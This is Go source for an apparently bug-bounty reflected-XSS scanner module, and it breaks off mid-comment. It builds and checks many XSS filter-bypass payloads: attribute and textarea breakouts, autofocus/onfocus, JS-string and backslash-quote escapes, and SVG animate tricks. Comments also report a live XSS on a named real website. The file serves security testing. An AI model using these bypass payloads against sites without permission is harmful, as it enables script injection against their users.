// Package reflectedxss tests for reflected (first-order) Cross-Site
// Scripting: submitting a distinctive, tag-shaped marker
// ("<bbtool-xss-XXXXXX>") into a query parameter or form field, then
// checking whether that exact tag comes back verbatim in the SAME
// response, in a position where a real browser would actually parse
// and render it as markup -- not merely appear somewhere in the raw
// bytes.
//
// Three payload variants are tried per field/param: the marker on its
// own (for a plain HTML-text context), and two attribute-breakout
// variants ("><marker and '><marker) that close out of a
// double-quoted or single-quoted attribute value first. All three
// confirm the same way: does the literal tag show up unescaped.
//
// A fake, non-existent tag name is used (the same technique
// storedxss already uses) rather than a real payload like
// <script>alert(1)</script>: an unknown tag still parses as a real,
// renderable element (an HTMLUnknownElement) in every browser, so its
// surviving unescaped is exactly as strong a proof of "this sink
// doesn't HTML-escape user input" as a working <script> tag would be,
// without needing to actually execute anything or drive a headless
// browser.
//
// "Reflected verbatim" alone isn't proof, though -- unlike this
// project's other injection checks (where the concern is a payload
// merely being echoed back with nothing having executed server-side),
// here the risk runs the other way: the response might not be
// something a browser renders as HTML at all (a JSON API response,
// say, which would show the marker as escaped text like
// <bbtool-xss...), or the marker might land inside a <script>,
// <style>, or <textarea> block, or an HTML comment, none of which a
// browser executes as markup. So a match only counts if the
// response's Content-Type looks HTML-ish AND the marker survives
// after those non-executable regions are stripped out first.
//
// A candidate that clears the check above is still only proof the
// SINK doesn't HTML-escape input -- never proof a real browser
// actually executes anything there (a CSP header could block an
// inline script outright; the harmless fake tag survives unescaped
// but a REAL <script>/event-handler variant might still get blocked
// or transformed some other way this project's own stripping logic
// doesn't model). Every confirmed candidate is therefore re-verified
// with xssverify: the exact same payload, with its inert tag swapped
// for a real, minimal execution probe (xssverify.ExecutionScript),
// replayed through a real headless browser. Only when that probe
// actually executes does this package claim Exploited:true and
// SeverityCritical; when verification is unavailable or inconclusive
// (CSP blocked it, a slow/hung page timed out, ...), the finding is
// still reported -- reflecting unescaped IS a real bug worth fixing --
// but at the more conservative SeverityMedium/Exploited:false a
// heuristic-only result deserves.
package reflectedxss

import (
	"bytes"
	"context"
	"crypto/rand"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	"net/url"
	"regexp"
	"strconv"
	"strings"
	"time"

	"bbtool/internal/htmlform"
	"bbtool/internal/httpproxy"
	"bbtool/internal/modules/apischema"
	"bbtool/internal/modules/xssverify"
	"bbtool/internal/oob"
	"bbtool/internal/ratelimit"
	"bbtool/internal/rawreq"
)

const (
	SeverityCritical = "critical"
	SeverityMedium   = "medium"

	maxParamsPerURL    = 8
	maxFieldsPerForm   = 8
	maxPathSegmentsXSS = 8

	// maxDanglingMarkupOOBAttempts bounds testDanglingMarkup's own worst
	// case: up to maxParamsPerURL params x len(danglingMarkupBreakoutPrefixes)
	// prefixes could all pass the cheap pre-filter on a genuinely
	// reflective page, and each one that does pays a real OOB provider's
	// own multi-second wait (BurpOOBConfirmer's DefaultCollaboratorWait is
	// 45s) SEQUENTIALLY -- unbounded, that's up to several minutes stalling
	// a single page, echoing this project's own prior hang-bug history.
	// Capped at 3: enough to try a couple of contexts/params without
	// risking a multi-minute stall on any one page.
	maxDanglingMarkupOOBAttempts = 3
)

// Finding is one observation from this package.
type Finding struct {
	Title       string
	Severity    string
	Description string
	Evidence    string
	URL         string
	Exploited   bool
	RawRequest  string
	// Screenshot is a PNG capture of the page at the moment xssverify
	// confirmed real JS execution (nil unless Exploited/Critical) --
	// visible proof of exploitation, not just a text claim.
	Screenshot []byte
}

func randomMarker() string {
	b := make([]byte, 6)
	if _, err := rand.Read(b); err != nil {
		return "fallback"
	}
	return hex.EncodeToString(b)
}

// payloadVariant is one distinct injection shape tried per field/param/
// segment. confirm decides whether the response proves this exact
// variant landed somewhere a browser would actually act on; execPayload
// derives the real, minimal execution-probe form of an already-
// confirmed payload (see execPayloadFor/jsExecPayload's own doc
// comments) for xssverify re-verification. requireExecProof marks a
// variant whose STATIC confirm() alone is too weak to safely report on
// its own -- see the JS-context variants' own doc comment below for
// why; those NEVER produce a finding unless xssverify independently
// observed real execution, unlike the original HTML-markup variants
// (confirm() there is mechanically strong enough -- real bracket/quote-
// position walking, not just substring matching -- to stand alone at a
// lower, heuristic-only severity).
type payloadVariant struct {
	name    string
	build   func(marker string) string
	confirm func(body, contentType, payload string) bool
	// execPayload returns every real execution-probe candidate worth
	// trying for an already-confirmed payload, in order -- a caller
	// tries each (via ConfirmGET/ConfirmFormSubmit) until one confirms,
	// rather than betting everything on the first shape happening to
	// survive whatever output filter this specific sink runs. See
	// execPayloadFor's own doc comment for why more than one candidate
	// can matter (a filter that targets one recognizable dangerous
	// shape, most often "<script", while leaving every other equally-
	// dangerous shape unchecked) -- most variants here still only ever
	// produce exactly one candidate (jsExecPayload/jsURLExecPayload,
	// substituting into an already-fixed JS context where only one
	// probe shape even applies).
	execPayload      func(payload, marker string) []string
	requireExecProof bool
}

var payloadVariants = []payloadVariant{
	{"HTML text context", func(marker string) string { return tag(marker) }, reflectedConfirmed, execPayloadFor, false},
	{"double-quoted attribute breakout", func(marker string) string { return `">` + tag(marker) }, reflectedConfirmed, execPayloadFor, false},
	{"single-quoted attribute breakout", func(marker string) string { return `'>` + tag(marker) }, reflectedConfirmed, execPayloadFor, false},

	// Found live (2026-09-26, PortSwigger Web Security Academy lab
	// "Reflected XSS into attribute with angle brackets HTML-encoded"):
	// a template that HTML-encodes "<"/">" specifically but leaves the
	// quote character itself untouched defeats BOTH attribute-breakout
	// variants above -- their payloads always end in tag(marker), a
	// literal "<...>", which becomes inert "&lt;...&gt;" text the
	// instant it's encoded, even though the quote-breakout itself
	// (confirmed live: value="" landed right after value=") worked
	// perfectly. This is also a common REAL-WORLD filter mistake, not
	// just a lab construct -- angle-bracket encoding is the single most
	// common naive XSS mitigation, and quote characters are exactly the
	// kind of "surely harmless" character such a filter forgets. No new
	// tag is created at all here: the payload closes the CURRENT
	// attribute's own quote and adds a brand-new attribute --
	// autofocus+onfocus -- to the SAME existing tag (verified live:
	// value="" autofocus onfocus="..." x=""> is valid markup a real
	// browser parses and acts on). autofocus fires onfocus
	// automatically on page load -- no click/interaction needed, unlike
	// svgAnimateHrefBuild below. The trailing x=" reopens a dummy
	// attribute so the template's own trailing quote+">" (still
	// appended right after our payload) closes THAT instead of leaving
	// a dangling stray quote that could corrupt the rest of the tag.
	{"double-quoted attribute breakout via new attribute (no angle brackets needed)", attrEventHandlerDoubleQuoteBuild, attrEventHandlerConfirm, jsExecPayload, false},
	{"single-quoted attribute breakout via new attribute (no angle brackets needed)", attrEventHandlerSingleQuoteBuild, attrEventHandlerConfirm, jsExecPayload, false},

	// A value reflected inside a <textarea>...</textarea> element (a
	// "sticky form" redisplaying a submitted comment/message field for
	// re-editing is the overwhelmingly common real case) sits in
	// RAWTEXT content -- a real browser's HTML parser looks ONLY for
	// the literal "</textarea>" end tag to know where that element's
	// content stops; it does NOT interpret anything else inside,
	// including a bare "<script>...</script>", as real markup at all.
	// Every bare-tag/attribute-breakout variant above therefore cannot
	// ever confirm anything here even when the sink is genuinely
	// unescaped: reflectedConfirmed's own textareaBlockRe correctly
	// strips the real textarea's content before checking (a deliberate
	// false-positive guard -- inert text inside a textarea is not a
	// working XSS), which also means tag(marker) landing INSIDE that
	// block is silently discarded along with it. The fix isn't a new
	// confirm() -- it's closing the real element FIRST: a leading
	// "</textarea>" ends the genuine element early, so tag(marker)
	// that follows lands in ordinary document flow, past where
	// textareaBlockRe's own match ends, and survives to be checked
	// exactly like the plain "HTML text context" variant's tag would
	// anywhere else. Found live (2026-10-08, sipower.us): a real,
	// manually-confirmed reflected XSS in a contact form's Message
	// field -- bbtool's own "HTML text context" variant (a bare tag,
	// no breakout) reflected into the Message textarea verbatim but
	// was correctly NOT confirmed (genuinely inert there); the
	// identical field, with "</textarea>" prepended, breaks out for
	// real -- confirmed directly against the live target: the
	// server's own response literally shows </textarea><script>...
	// </script></textarea>, a real script element in normal document
	// flow a browser parses and executes.
	{"textarea breakout", func(marker string) string { return "</textarea>" + tag(marker) }, reflectedConfirmed, execPayloadFor, false},

	// A value reflected inside a <script> block's JS-string-literal
	// context (e.g. var x = "VALUE";) that's only HTML-escaped (or not
	// escaped at all), never JS-string-escaped, lets an attacker close
	// the string/expression AND the enclosing </script> tag itself,
	// injecting a brand-new element that renders independently outside
	// the script block -- a real-world pattern seen live (HackerOne
	// #840759, #846338: both closed a script/template-literal context
	// with "</script>" then injected a fresh tag/alert). Confirmed real-
	// world exact form: `abc`;return false});});alert`xss`;</script>`.
	{"script-context breakout", func(marker string) string { return "</script>" + tag(marker) }, reflectedConfirmed, execPayloadFor, false},

	// ---- JS-context variants (PortSwigger Web Security Academy labs
	// "Reflected XSS into a JavaScript string with angle brackets
	// HTML-encoded", "...with single quote and backslash escaped", and
	// "...into a template literal with angle brackets, single, double
	// quotes, backslash and backticks Unicode-escaped") ----
	//
	// These target a value reflected inside an EXISTING <script>
	// block's own JS -- a string-literal argument, an event-handler
	// attribute's JS body, or a template-literal interpolation -- where
	// no HTML tag is ever created at all, so the tag-breakout variants
	// above can never confirm anything here even when the sink is
	// genuinely vulnerable. jsConfirm (see its own doc comment) is
	// deliberately a much WEAKER, purely textual check than
	// reflectedConfirmed's real bracket/quote-position walking: it
	// cannot tell whether the surrounding quote character actually
	// matches the template's own (a double-quote-breakout payload can
	// sit completely inertly, byte-for-byte intact, inside a single-
	// quoted string that never needed a double quote escaped at all),
	// so requireExecProof=true on every one of these -- they NEVER
	// produce a finding unless xssverify's real headless browser
	// independently observed the swapped-in execution probe actually
	// run. jsConfirm's only job is a cheap pre-filter, saving a real
	// browser call on a page where the payload was never even reflected
	// at all.
	{"JS string context, single-quote breakout", jsSingleQuoteBuild, jsConfirm, jsExecPayload, true},
	{"JS string context, double-quote breakout", jsDoubleQuoteBuild, jsConfirm, jsExecPayload, true},
	// Real PortSwigger-taught bypass for a template that escapes a bare
	// quote (' -> \') but does so with a naive find-replace: sending a
	// quote ALREADY preceded by our own backslash makes that escaping
	// produce two consecutive backslashes (a single literal backslash
	// in JS) immediately before the now-UNescaped quote, which still
	// closes the string exactly as if no escaping had happened at all.
	{"JS string context, backslash-prepended single-quote bypass", jsBackslashSingleQuoteBuild, jsConfirm, jsExecPayload, true},
	{"JS string context, backslash-prepended double-quote bypass", jsBackslashDoubleQuoteBuild, jsConfirm, jsExecPayload, true},
	// A template literal's ${...} is live JS interpolation with no
	// quote/breakout needed at all -- if the reflected value lands
	// inside a backtick-delimited string unescaped, "${...}" alone is
	// enough.
	{"JS template-literal interpolation", jsTemplateLiteralBuild, jsConfirm, jsExecPayload, true},

	// Found live (2026-09-24): the four string-breakout variants above
	// assume a STATEMENT-shaped context (var x = 'VALUE';), where a bare
	// ";" after the closing quote is already a complete, valid statement
	// terminator. A value sitting inside a FUNCTION-CALL argument
	// instead (onclick="doSomething('VALUE')", a real, common event-
	// handler shape) needs its enclosing "(" closed too -- injecting a
	// bare "';" there is a syntax error (an unclosed call), which a real
	// headless browser correctly refuses to execute, silently
	// mis-reporting a genuinely working breakout as "not confirmed."
	// These four variants close the call first.
	{"JS function-call-argument context, single-quote breakout", jsCallSingleQuoteBuild, jsConfirm, jsExecPayload, true},
	{"JS function-call-argument context, double-quote breakout", jsCallDoubleQuoteBuild, jsConfirm, jsExecPayload, true},
	{"JS function-call-argument context, backslash-prepended single-quote bypass", jsCallBackslashSingleQuoteBuild, jsConfirm, jsExecPayload, true},
	{"JS function-call-argument context, backslash-prepended double-quote bypass", jsCallBackslashDoubleQuoteBuild, jsConfirm, jsExecPayload, true},

	// PortSwigger Web Security Academy lab "Reflected XSS in a
	// JavaScript URL with some characters blocked": the value becomes
	// the entire javascript: URL body of an anchor's href attribute
	// (href="javascript:VALUE"), with a filter stripping parentheses
	// specifically -- every other JS-context variant above assumes
	// parentheses are always available (jsMarker itself is a hard-coded
	// "()" call), so none of them can even form a textual payload that
	// survives this filter intact. See jsURLNoParensBuild's own doc
	// comment for the parenthesis-free technique.
	{"JavaScript URL context, no parentheses (tagged template literal)", jsURLNoParensBuild, jsURLConfirm, jsURLExecPayload, true},

	// ---- Tag/attribute-filter-bypass variants (PortSwigger Web
	// Security Academy labs "Reflected XSS into HTML context with most
	// tags and attributes blocked", "...with all tags blocked except
	// custom ones", "...with some SVG markup allowed", "...with event
	// handlers and href attributes blocked") ----
	//
	// Both reuse reflectedConfirmed/jsExecPayload exactly like the
	// original tag-based variants -- reflectedConfirmed's own bracket/
	// attribute-position walking is generic over ANY complete payload
	// string, not just the original 3 shapes, and jsExecPayload's
	// substitution only needs jsMarker(marker) embedded SOMEWHERE in
	// the payload (here, as an event-handler attribute's value rather
	// than a JS-string breakout) -- no new confirm/exec logic needed at
	// all, only new payload shapes.
	{"custom-element autofocus/onfocus (tag/attribute allowlist bypass)", customTagAutofocusBuild, reflectedConfirmed, jsExecPayload, false},
	{"SVG <animate onbegin> (obscure event handler, blocklists rarely cover it)", svgAnimateOnbeginBuild, reflectedConfirmed, jsExecPayload, false},
	// PortSwigger Web Security Academy lab "Reflected XSS with event
	// handlers and href attributes blocked" -- the REAL, current, more
	// robust answer to that specific lab: a filter that strips EVERY
	// "on*" attribute (not just the common onerror/onload/onclick names)
	// defeats svgAnimateOnbeginBuild above too, since onbegin IS still
	// an "on*"-shaped attribute name. This technique uses no event-
	// handler attribute at all: SVG's <animate attributeName="href"
	// values="javascript:...."> ANIMATES the enclosing real <a>'s own
	// href to a javascript: URI at runtime -- the static markup never
	// contains "javascript:" inside an actual href= attribute for a
	// naive filter to catch, only inside <animate>'s own "values"
	// attribute. Requires a real click on the anchor to navigate (SVG
	// <a> supports javascript: hrefs exactly like an HTML one) --
	// xssverify's own click-simulation (see its clickInjectedProbeIfPresent
	// doc comment) climbs to the nearest <a> ancestor specifically for
	// this case, since the flag text lands in the <animate>'s own
	// attribute, not the <a>'s.
	{"SVG <animate attributeName=href> (no event-handler attribute at all, click required)", svgAnimateHrefBuild, reflectedConfirmed, jsExecPayload, false},
}

func tag(marker string) string { return "<bbtool-xss-" + marker + ">" }

// scriptContextBreakoutConfirmed emulates a real browser's own
// <script>...</script> tag pairing, scoped to the ONE occurrence of
// our own payload, rather than searching stripNonExecutableRegions'
// output for a substring: does our own injected "</script>" genuinely
// close the NEAREST preceding real <script> tag -- i.e. is it the
// FIRST "</script" the parser would encounter after that opening tag --
// rather than some OTHER, unrelated "</script>"-shaped text elsewhere
// on the page, or our own injected text sitting somewhere that was
// never inside any <script> tag at all (an ordinary attribute value,
// most commonly). Mirrors storedxss's identical sibling function --
// see its own doc comment for the full two-bugs-stacked history this
// replaced (a naive substring check here would carry the exact same
// risk this package's own sibling ran into, even though reflectedxss's
// single-request-per-check shape makes it far less likely to actually
// trigger in practice).
func scriptContextBreakoutConfirmed(body, payload string) bool {
	idx := strings.Index(body, payload)
	if idx == -1 {
		return false
	}
	lower := strings.ToLower(body)
	lastOpen := strings.LastIndex(lower[:idx], "<script")
	if lastOpen == -1 {
		return false // never inside any <script> tag at all
	}
	firstClose := strings.Index(lower[lastOpen:], "</script")
	if firstClose == -1 {
		return false
	}
	return lastOpen+firstClose == idx
}

// textareaBreakoutConfirmed is scriptContextBreakoutConfirmed's exact
// sibling for the "textarea breakout" variant (see that payloadVariants
// entry's own doc comment): its payload's own leading "</textarea>" is
// DESIGNED to be consumed by stripNonExecutableRegions' textareaBlockRe
// (that consumption IS the breakout -- it's what proves a genuinely
// open <textarea> element got closed early), so reflectedConfirmed's
// normal stripped-body search can never find this payload intact,
// identically to why the script-context variant needs its own confirm
// function instead. Works on the RAW (unstripped) body for the same
// reason: confirms the payload landed at a position where the nearest
// preceding "<textarea" and the first "</textarea" after it line up
// EXACTLY at that position, i.e. this specific occurrence really did
// close a real, still-open textarea element -- not merely that the
// tag reappears somewhere else on the page.
func textareaBreakoutConfirmed(body, payload string) bool {
	idx := strings.Index(body, payload)
	if idx == -1 {
		return false
	}
	lower := strings.ToLower(body)
	lastOpen := strings.LastIndex(lower[:idx], "<textarea")
	if lastOpen == -1 {
		return false // never inside any <textarea> element at all
	}
	firstClose := strings.Index(lower[lastOpen:], "</textarea")
	if firstClose == -1 {
		return false
	}
	return lastOpen+firstClose == idx
}

// attrEventHandlerDoubleQuoteBuild/attrEventHandlerSingleQuoteBuild are
// the payloadVariant table's own attribute-event-handler-breakout
// builds -- see that table entry's doc comment for the full technique
// and why it exists (angle brackets encoded, quote character not).
// tabindex="1" guarantees the enclosing element is focusable (so
// autofocus/onfocus actually fires) regardless of whether the original
// tag was naturally focusable on its own, exactly like
// customTagAutofocusBuild's own use of it below.
func attrEventHandlerDoubleQuoteBuild(marker string) string {
	return `" autofocus tabindex="1" onfocus="` + jsMarker(marker) + `" x="`
}
func attrEventHandlerSingleQuoteBuild(marker string) string {
	return `' autofocus tabindex='1' onfocus='` + jsMarker(marker) + `' x='`
}

// attrEventHandlerConfirm confirms attrEventHandlerDoubleQuoteBuild/
// attrEventHandlerSingleQuoteBuild landed genuinely inside an already-
// open attribute value (proving the payload's own leading quote really
// closed a real, unescaped attribute and added a new one to the SAME
// tag) rather than merely surviving as inert text outside any tag.
// reflectedConfirmed doesn't apply here: its bracket-position walking
// is built around a payload containing a literal "<...>" tag, which
// this payload deliberately never has (see the table entry's own doc
// comment for why).
func attrEventHandlerConfirm(body, contentType, payload string) bool {
	if !looksLikeHTML(contentType, body) {
		return false
	}
	stripped := stripNonExecutableRegions(body)
	idx := strings.Index(stripped, payload)
	if idx == -1 {
		return false
	}
	return insideAttributeValue(stripped, idx)
}

// jsMarker is the harmless, distinctive JS "statement" every JS-context
// variant's static confirm() searches for -- shaped like a real
// function call (so it reads as plausible JS, matching the surrounding
// statement style) but never actually invoked: jsExecPayload always
// substitutes it for xssverify.ExecutionScriptJS before any real
// browser ever loads the page, so "bbtoolxssMARKER is not a function"
// is never actually hit.
func jsMarker(marker string) string { return "bbtoolxss" + marker + "()" }

func jsSingleQuoteBuild(marker string) string          { return `';` + jsMarker(marker) + `;//` }
func jsDoubleQuoteBuild(marker string) string          { return `";` + jsMarker(marker) + `;//` }
func jsBackslashSingleQuoteBuild(marker string) string { return `\';` + jsMarker(marker) + `;//` }
func jsBackslashDoubleQuoteBuild(marker string) string { return `\";` + jsMarker(marker) + `;//` }
func jsTemplateLiteralBuild(marker string) string      { return "${" + jsMarker(marker) + "}" }

func jsCallSingleQuoteBuild(marker string) string          { return `');` + jsMarker(marker) + `;//` }
func jsCallDoubleQuoteBuild(marker string) string          { return `");` + jsMarker(marker) + `;//` }
func jsCallBackslashSingleQuoteBuild(marker string) string { return `\');` + jsMarker(marker) + `;//` }
func jsCallBackslashDoubleQuoteBuild(marker string) string { return `\");` + jsMarker(marker) + `;//` }

// jsMarkerNoParens is jsMarker's parenthesis-free sibling, for a
// context where a filter strips "(" and ")" specifically (PortSwigger
// Web Security Academy's "Reflected XSS in a JavaScript URL with some
// characters blocked" lab). A tagged template literal call
// (fn`literal`) invokes fn with no parentheses at all -- valid ES6
// syntax. Never actually invoked (bbtoolxssMARKER is not a real
// function) for the same reason jsMarker's own "()" call never is:
// jsURLExecPayload substitutes this for the real execution probe
// before any real browser ever loads the page, and that probe --
// xssverify.ExecutionScriptJS -- is itself a bare "window.x=true"
// assignment needing no parentheses either, so no other part of the
// existing verification pipeline needs to change to support this.
func jsMarkerNoParens(marker string) string { return "bbtoolxss" + marker + "``" }

// jsURLNoParensBuild is the payload itself: the bare marker call alone
// is already a complete, standalone, executable JS statement in a
// javascript: URL context -- no quote/statement breakout needed, since
// the whole href value is already attacker-controlled JS, unlike the
// JS-string-context variants above which are breaking OUT of an
// existing surrounding string literal.
func jsURLNoParensBuild(marker string) string { return jsMarkerNoParens(marker) }

// jsURLHrefRe matches an anchor's href attribute opening into a
// javascript: URL, capturing which quote character (" or ') it used --
// jsURLConfirm needs to know the exact quote so it can tell whether
// that SAME quote closed the attribute again before the payload's own
// position, the same "still inside this one open attribute value"
// discipline insideAttributeValue applies more generally elsewhere in
// this file.
var jsURLHrefRe = regexp.MustCompile(`(?i)href\s*=\s*(["'])\s*javascript:`)

// jsURLConfirm is jsConfirm's javascript:-href-scoped sibling: the bare
// marker-call text alone (no quote/breakout prefix, unlike every other
// JS-context variant) is generic enough that a plain
// strings.Contains(body, payload) would over-match against unrelated
// page content. Scoping the check to "the nearest preceding
// href=(quote)javascript: with that same quote not yet closed again"
// keeps this variant's cheap textual pre-filter meaningfully targeted
// -- requireExecProof=true on the variant itself still means this is
// only ever a pre-filter, never the actual proof.
func jsURLConfirm(body, _, payload string) bool {
	idx := strings.Index(body, payload)
	if idx == -1 {
		return false
	}
	matches := jsURLHrefRe.FindAllStringSubmatchIndex(body[:idx], -1)
	if len(matches) == 0 {
		return false
	}
	last := matches[len(matches)-1]
	quote := body[last[2]:last[3]]
	between := body[last[1]:idx]
	return !strings.Contains(between, quote)
}

// jsURLExecPayload is jsExecPayload's parenthesis-free sibling: swaps
// jsMarkerNoParens(marker) -- not jsMarker(marker) -- for the real
// execution probe, since this variant's payload never contained the
// parenthesized marker call to begin with.
func jsURLExecPayload(payload, marker string) []string {
	return []string{strings.Replace(payload, jsMarkerNoParens(marker), xssverify.ExecutionScriptJS(marker), 1)}
}

// customTagAutofocusBuild builds a complete, standalone custom-element
// tag (its name is already hyphenated -- a valid HTML5 custom-element
// name -- so it survives a filter blocking every KNOWN real tag name
// while still parsing as a real, focusable element in any browser) with
// autofocus + tabindex="1" (autofocus works on ANY focusable element,
// per the HTML Living Standard, not just form controls) so onfocus
// fires automatically on page load, with no click/interaction needed --
// covers "most tags/attributes blocked" and "all tags blocked except
// custom ones" (a filter allowlisting only known-safe tags has nothing
// to allowlist here at all, since the tag name is synthesized fresh
// per run and can never appear on any real allowlist).
func customTagAutofocusBuild(marker string) string {
	return fmt.Sprintf(`<%s tabindex="1" onfocus="%s" autofocus>`, "bbtool-xss-"+marker, jsMarker(marker))
}

// svgAnimateOnbeginBuild covers "some SVG markup allowed" and "event
// handlers and href attributes blocked": onbegin is an SVG animation-
// element-specific event that fires automatically once the element is
// parsed (repeatCount="1" bounds it to firing exactly once, dur="1s"
// keeps the wait short) -- a blocklist built around the common HTML
// event-handler names (onerror/onload/onclick) very commonly misses
// it, and it needs neither an href attribute nor any of the usual
// "on*" names such a blocklist would specifically target.
func svgAnimateOnbeginBuild(marker string) string {
	return fmt.Sprintf(`<svg><animate onbegin="%s" attributeName="x" dur="1s" repeatCount="1"></animate></svg>`, jsMarker(marker))
}

// svgAnimateHrefBuild covers "event handlers and href attributes
// blocked" specifically: no "on*" attribute and no static
// href="javascript:..." for a naive filter to ever see -- the href is
// set to a javascript: URI at RUNTIME by the <animate> element
// animating it, which a filter only inspecting the static markup's own
// href= attribute value never catches. fill="freeze" keeps the
// animated href in place after the animation completes, rather than
// reverting. dur="1ms" is deliberate, not arbitrary: the SMIL spec
// leaves an <animate> with no dur at all in an "indefinite"-duration
// state, which real browsers resolve inconsistently -- found live
// (2026-09-24): omitting dur worked reliably in isolation (a freshly
// launched browser) but became genuinely flaky once run later in a long
// test suite against the SAME long-lived shared browser instance,
// exactly the kind of spec-undefined timing this project's own "no
// false positives/negatives by design" standard can't tolerate. An
// explicit, very short, well-defined duration removes the ambiguity
// entirely -- the animation still completes and freezes essentially
// instantly, just deterministically so.
func svgAnimateHrefBuild(marker string) string {
	return fmt.Sprintf(`<svg><a><animate attributeName="href" values="javascript:%s" dur="1ms" fill="freeze" /><text x="20" y="20">Click me</text></a></svg>`, jsMarker(marker))
}

// jsConfirm is a deliberately weak, purely textual pre-filter: does the
// exact payload text (breakout syntax included) appear verbatim,
// unescaped, ANYWHERE in the raw response body. See the JS-context
// variant table entries' own doc comment for why this alone is never
// trusted to report a finding (requireExecProof is always true for
// every variant that uses this) -- its only job is avoiding a real
// headless-browser call on a page where the payload was never even
// reflected back at all.
func jsConfirm(body, _, payload string) bool {
	return strings.Contains(body, payload)
}

// jsExecPayload derives the real execution-probe form of an
// already-(weakly)-confirmed JS-context payload: the harmless
// jsMarker(marker) call, swapped for xssverify.ExecutionScriptJS --
// the bare-statement sibling of the HTML-context variants'
// ExecutionScript, since these payloads are already inside a live JS
// context and wrapping the probe in its own <script> tags here would
// either do nothing or land somewhere no browser ever parses as markup
// at all. See xssverify.ExecutionScriptJS's own doc comment.
func jsExecPayload(payload, marker string) []string {
	return []string{strings.Replace(payload, jsMarker(marker), xssverify.ExecutionScriptJS(marker), 1)}
}

var (
	scriptBlockRe   = regexp.MustCompile(`(?is)<script\b[^>]*>.*?</script\s*>`)
	styleBlockRe    = regexp.MustCompile(`(?is)<style\b[^>]*>.*?</style\s*>`)
	textareaBlockRe = regexp.MustCompile(`(?is)<textarea\b[^>]*>.*?</textarea\s*>`)
	htmlCommentRe   = regexp.MustCompile(`(?s)<!--.*?-->`)
)

// stripNonExecutableRegions removes the contents of <script>, <style>,
// and <textarea> elements and any HTML comment, so a marker that only
// landed in one of those (never rendered/executed as markup) isn't
// mistaken for a real hit.
func stripNonExecutableRegions(body string) string {
	out := scriptBlockRe.ReplaceAllString(body, "")
	out = styleBlockRe.ReplaceAllString(out, "")
	out = textareaBlockRe.ReplaceAllString(out, "")
	out = htmlCommentRe.ReplaceAllString(out, "")
	return out
}

func looksLikeHTML(contentType, body string) bool {
	if contentType != "" {
		return strings.Contains(strings.ToLower(contentType), "html")
	}
	lower := strings.ToLower(body)
	return strings.Contains(lower, "<html") || strings.Contains(lower, "<!doctype") || strings.Contains(lower, "<body")
}

// reflectedConfirmed reports whether payload -- the EXACT string sent,
// prefix included for the attribute-breakout variants -- appears
// verbatim, unescaped, in a position a browser would actually render.
// Checking the whole payload (not just tag(marker) alone) matters for
// the two breakout variants: HTML angle brackets sitting inert inside a
// quoted attribute value are just text, not markup, to a real browser,
// so a template that HTML-escapes the quote character (blocking the
// real breakout) but fails to escape "<"/">" would otherwise leave the
// unescaped tag sitting harmlessly inside the attribute value --
// requiring the breakout prefix immediately adjacent to the tag is what
// actually proves the attribute value was broken out of, not merely
// that the tag reappears somewhere nearby.
func reflectedConfirmed(body, contentType, payload string) bool {
	if !looksLikeHTML(contentType, body) {
		return false
	}
	stripped := stripNonExecutableRegions(body)

	// The script-context-breakout variant's own leading "</script>" is
	// DESIGNED to be consumed by stripNonExecutableRegions itself --
	// that IS the breakout: a genuinely still-open <script> block the
	// value landed inside gets closed early by this literal text, which
	// is exactly what scriptBlockRe's own non-greedy match then strips
	// (from the block's real opening tag through this injected
	// "</script>"). So unlike the attribute-breakout variants below,
	// this one must look for just the tag that follows the prefix, not
	// the whole payload string -- the whole string would never survive
	// stripping even in the genuinely vulnerable case, since the prefix
	// itself is what triggers (and gets consumed by) the strip.
	if strings.HasPrefix(payload, "</script>") {
		// Delegates entirely to scriptContextBreakoutConfirmed (see its
		// own doc comment) rather than the generic stripped/
		// insideAttributeValue path below: this variant's own payload
		// contains a literal "</script>" it WANTS consumed as a real tag
		// pairing, which insideAttributeValue's backward "nearest
		// preceding '<'" scan can't reliably tell apart from an
		// unrelated one elsewhere on the page (found live, 2026-09-26,
		// PortSwigger Web Security Academy lab "Stored XSS into anchor
		// href attribute with double quotes HTML-encoded" -- the
		// identical shape applies here too, not just to storedxss's own
		// sibling check).
		return scriptContextBreakoutConfirmed(body, payload)
	}
	// The "textarea breakout" variant's own leading "</textarea>" is
	// the exact same shape of self-consuming prefix, for the exact
	// same reason -- see textareaBreakoutConfirmed's own doc comment.
	if strings.HasPrefix(payload, "</textarea>") {
		return textareaBreakoutConfirmed(body, payload)
	}

	idx := strings.Index(stripped, payload)
	if idx == -1 {
		return false
	}
	// The two attribute-breakout variants (payload starting with "> or
	// '>) already prove a real markup context themselves -- finding
	// that leading quote+">" immediately followed by the tag verbatim
	// means it genuinely closed an attribute value and opened a new
	// tag. Only the bare, no-breakout-prefix variant needs the extra
	// check below: without it (found live as a real false-positive
	// gap), a template that HTML-escapes the quote character (blocking
	// the real breakout) but fails to escape "<"/">" would still leave
	// the plain tag sitting UNESCAPED but INERT inside a still-open
	// quoted attribute value (e.g. value="<bbtool-xss-abc>") -- real,
	// unescaped bytes, but never parsed as markup by a browser, since
	// angle brackets inside an open quoted attribute value are just
	// text to it.
	if strings.HasPrefix(payload, `">`) || strings.HasPrefix(payload, `'>`) {
		return true
	}
	return !insideAttributeValue(stripped, idx)
}

// insideAttributeValue reports whether idx (a match position in body)
// sits inside a still-open attribute value -- quoted OR unquoted -- of
// the nearest enclosing tag. Walks the tag's own markup character by
// character, from its opening "<" forward to idx, tracking a small
// parser state (outside any value / just saw "=" / inside a
// double-quoted value / inside a single-quoted value / inside an
// unquoted value) -- quote state toggles ONLY on the SAME quote
// character that opened the current value, so a double-quoted value's
// own embedded apostrophe (title="Editor's choice") is just an inert
// character inside an already-open region, never mistaken for the
// start/end of a DIFFERENT, single-quoted attribute's own value,
// exactly like a real browser's own HTML parser treats it.
//
// This replaces an earlier, broken implementation that counted total
// quote characters across the WHOLE tag (from its own "<" up to idx)
// and combined both counts with OR, plus a naive "does `between`
// contain any '>' at all" bail-out -- found live as a real bug in BOTH
// directions: an earlier, completely harmless apostrophe inside an
// already-closed double-quoted attribute could flip an unrelated LATER,
// single-quoted attribute's own accumulated parity to "even" and wrongly
// report a marker genuinely still trapped inside that attribute's
// quotes as real markup (a fabricated finding); and an earlier
// attribute's own value containing a literal, unescaped ">" character
// (title="1 > 0", ordinary comparison text) could trip the old naive
// "between contains '>'" bail-out early, wrongly concluding the tag's
// own real closing bracket had already been passed when it hadn't --
// suppressing a genuinely real finding in a LATER attribute that
// actually was inert. Walking character by character with real quote-
// state tracking makes both mistakes impossible: a literal ">" only
// ever ends tag-scanning when it's encountered OUTSIDE any open quote,
